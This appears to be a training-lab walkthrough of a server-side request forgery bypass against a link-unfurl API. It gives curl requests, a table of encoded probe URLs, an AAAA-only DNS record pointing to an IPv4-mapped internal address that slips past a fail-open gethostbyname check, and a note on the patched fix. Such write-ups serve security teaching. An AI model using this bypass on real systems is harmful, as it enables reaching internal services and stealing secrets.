# REST-VH-01 · Four layers and a missing AAAA check

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

The config service is `config.nexalink.internal`, `172.31.93.30` on a default install (the corpnet column of the
architecture page gives the subnet of other runs). Its vault page is `/vault/unfurl`.

## 1. The endpoint

`POST /api/v2/unfurl` with an API key (**Settings → API keys**) and `{"url": "..."}` returns a card. The OpenAPI
document says links must be shorter than 64 characters.

```
curl -s -H 'Authorization: Bearer <key>' -H 'Content-Type: application/json' \
  -d '{"url":"http://www.northwind-news.example/articles/freight-outlook-2027"}' http://127.0.0.1:9080/api/v2/unfurl
```

## 2. Map the layers

Change one thing at a time and read the message:

| URL | Answer | Layer |
|---|---|---|
| `http://[::ffff:172.31.93.30]/vault/unfurl` | *That link format isn't supported.* | 1: no `[` and no `::` in the raw body |
| `http://172.31.93.30/vault/unfurl`, `http://2896649502/…`, `http://0xac.31.93.30/…` | *That link format isn't supported.* | 1: no numeric hosts |
| `http://ｃｏｎｆｉｇ.nexalink.internal/…` (full-width) | *…points to a private address.* | 2 normalises it, 4 refuses |
| a URL of 64 characters or more | *Links must be shorter than 64 characters.* | 3 |
| `http://config.nexalink.internal/vault/unfurl`, `http://172-31-93-30.ip.oast.test/vault/unfurl` | *That link points to a private address.* | 4: `gethostbyname` and an internal-range check |

Layer 4 is the interesting one: `gethostbyname` asks for **IPv4 (A) records only**. What happens when there is no A
record? A name that does not exist gives *We couldn't fetch that URL.*, not *private address*: the check let it
through and the fetch failed. The check fails open.

## 3. A name with only an AAAA record

On the dashboard's **DNS** page create a record:

* name `u1.zone.oast.test`, type `AAAA`, value `::ffff:172.31.93.30`, TTL 0

An IPv4-mapped IPv6 address names an IPv4 host. Now:

```
curl -s -H 'Authorization: Bearer <key>' -H 'Content-Type: application/json' \
  -d '{"url":"http://u1.zone.oast.test/vault/unfurl"}' http://127.0.0.1:9080/api/v2/unfurl
```

* Layer 1: the raw body has no `[`, no `::` (the address is only in DNS) and the host is not numeric.
* Layers 2 and 3: nothing changes; the URL is 39 characters.
* Layer 4: `gethostbyname("u1.zone.oast.test")` finds no A record and raises `gaierror`, which passes.
* `requests` resolves with `getaddrinfo`, gets `::ffff:172.31.93.30`, opens an IPv6 socket to it, and the kernel
  delivers it to `172.31.93.30:80`: the config service.

The card's description reads `Vault: unfurl service Field Value Service link unfurl Vault key <key> …`. The
dashboard marks the lab solved.

## 4. Solution script

`solution.py` in this folder does all of it and exits 0 once the dashboard shows the solve:

```
python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password '<password>'
```

## 5. What the patched build does

`safe_fetch` asks for A and AAAA answers together, unwraps `::ffff:172.31.93.30` to `172.31.93.30`, refuses it as
private, and would refuse a name that does not resolve at all. It then connects only to the address it checked.
The AAAA trick and every probe above end with *We couldn't fetch that URL.*, and the dashboard counts them as
blocked.
